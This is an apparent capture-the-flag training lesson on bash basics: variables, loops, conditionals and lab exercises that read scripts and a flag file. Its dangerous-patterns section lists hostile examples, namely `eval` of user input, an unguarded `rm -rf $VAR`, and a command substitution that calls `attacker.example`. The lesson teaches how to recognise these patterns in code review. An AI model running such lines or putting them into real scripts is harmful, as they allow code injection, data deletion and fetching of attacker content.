# Bash Scripting for Security

## Introduction

Nobody pings 254 hosts by hand, and nobody reads 500 log lines one at a time. Security work is automation work. In this room you learn the core building blocks of bash — variables, loops, conditionals — by reading real operator scripts and learning to judge whether a script is safe or dangerous.

## Concept: Variables

A variable stores a value:

```bash
BACKUP_DIR="/backups/20240218"
echo "Backup goes to $BACKUP_DIR"
```

- `NAME="value"` — assign (no spaces around `=`).
- `$NAME` — use the value.
- Everything in bash is a string until a command interprets it.

## Concept: Loops

A `for` loop repeats a block for each item:

```bash
for file in /var/www/*; do
  cp "$file" /backups/
done
```

`while` loops repeat while a condition is true — perfect for reading a file line by line:

```bash
while read line; do
  echo "$line"
done < data.txt
```

Loops are how you sweep an entire subnet or process an entire log.

## Concept: Conditionals

`if` makes decisions:

```bash
if grep -q "^$USERNAME:" /etc/passwd; then
  echo "User $USERNAME exists"
else
  echo "User $USERNAME not found"
fi
```

- `-f file` — file exists, `-d dir` — directory exists, `-z string` — string empty.
- `&&` runs the next command only on success; `||` runs it only on failure.

## Concept: The dangerous patterns

Some patterns in a script should set off alarm bells:

- `eval "$input"` — turns a string into a command. If the string comes from a user, they control what runs. This is code injection.
- `rm -rf $VAR` — if `$VAR` is empty or attacker-controlled, this can delete everything.
- Unsanitized command substitution: `$(curl http://attacker.example)`.

When you review a script, ask: **where does the data come from, and can it become a command?**

## Exercise

Work through these steps in the automation lab:

1. Print your first message:
   ```
   echo "Hello, Cyber Arena"
   ```
2. Read the backup script and find its variable and loop:
   ```
   cat /home/dev/scripts/backup.sh
   ```
3. Read the user check script and find its conditional:
   ```
   cat /home/dev/scripts/usercheck.sh
   ```
4. Read the risky script and think about why `eval` is dangerous:
   ```
   cat /home/dev/scripts/risky.sh
   ```
5. Capture the flag:
   ```
   cat /home/dev/scripts/flag.txt
   ```

## Why this matters

- **Attackers** automate enumeration and exploitation (an Nmap sweep, a SQLi fuzzer, a credential-stuffing loop).
- **Defenders** automate log analysis, patch checks, and alert triage.
- **You** will write scripts to solve nearly every room from here on — and you will read other people's scripts to spot the injection bugs inside them.

## Recap

- Variables store values: `NAME="value"`, used with `$NAME`.
- Loops (`for`, `while`) repeat work — sweeping, parsing, processing.
- Conditionals (`if`/`then`/`else`) make decisions.
- `eval`, unsafe `rm -rf`, and unsanitized substitutions are injection-prone.

## Next room

Your first taste of secrets: **Hashing and Password Security**. You will learn how passwords are stored and cracked, and why a hash is not encryption.
